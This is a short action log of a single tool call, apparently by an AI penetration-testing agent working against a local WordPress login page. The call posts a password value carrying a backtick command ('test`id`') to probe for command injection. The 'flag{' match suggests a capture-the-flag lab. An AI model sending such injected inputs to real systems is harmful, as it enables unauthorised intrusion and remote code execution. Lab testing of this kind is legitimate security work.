# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试wp-login.php的pwd参数是否存在命令注入回显

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 测试pwd参数命令注入回显","directly_call_identifier":"cmdi_test_wp_login_pwd_param","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: wordpress_test_cookie=WP+Cookie+check","keyword":"uid=","method":"POST","post-params":"log=admin\u0026pwd=test%60id%60\u0026wp-submit=Acceder\u0026redirect_to=http%3A%2F%2F127.0.0.1%3A32798%2Fwp-admin%2F\u0026testcookie=1","redirect-times":0,"regexp-match":"uid=|root|www-data|flag\\{","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32798/wp-login.php"},"human_readable_thought":"测试wp-login.php的pwd参数是否存在命令注入回显","next_movements":[{"id":"locate_rce_vector","op":"doing"}]}
```

